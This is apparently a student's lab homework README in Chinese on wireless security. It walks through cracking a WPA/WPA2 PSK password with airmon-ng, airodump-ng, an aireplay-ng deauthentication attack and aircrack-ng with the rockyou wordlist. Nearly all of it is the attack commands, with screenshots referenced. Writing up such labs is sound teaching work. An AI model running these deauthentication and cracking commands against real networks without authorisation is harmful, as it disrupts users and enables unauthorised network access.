# 第六次作业
## 课堂内容
加入无线网络 WEP
加入无线网络 WPA/WPA2 PSK
WPA/WPA2 PSK 破解实验
## 实验一：WPA/WPA2 PSK破解
实验步骤
使用你的设备，例如手机，连接目标 WiFi，模仿真实环境。
### 1. 在监视模式下启动⽆线⽹络抓包
```
airmon-ng start wlan0
sudo airodump-ng wlan0mon --channel 11 -w saved --beacons
```
![1779345166819](image/README/1779345166819.png)
![1779345238006](image/README/1779345238006.png)
### 2. 开启⼀个新的终端，进⾏ Deauthentication 攻击
```
sudo aireplay-ng --deauth 0 -a 82:1C:6D:AA:EC:BF wlan0mon
```
![1779345869123](image/README/1779345869123.png)
### 3. 使⽤ aircrack-ng 完成密码破解
```
sudo aircrack-ng \
-w /usr/share/wordlists/rockyou.txt \
-b 80:EA:07:79:88:CC \
saved-02.cap
```
![1779346065726](image/README/1779346065726.png)
![1779346203945](image/README/1779346203945.png)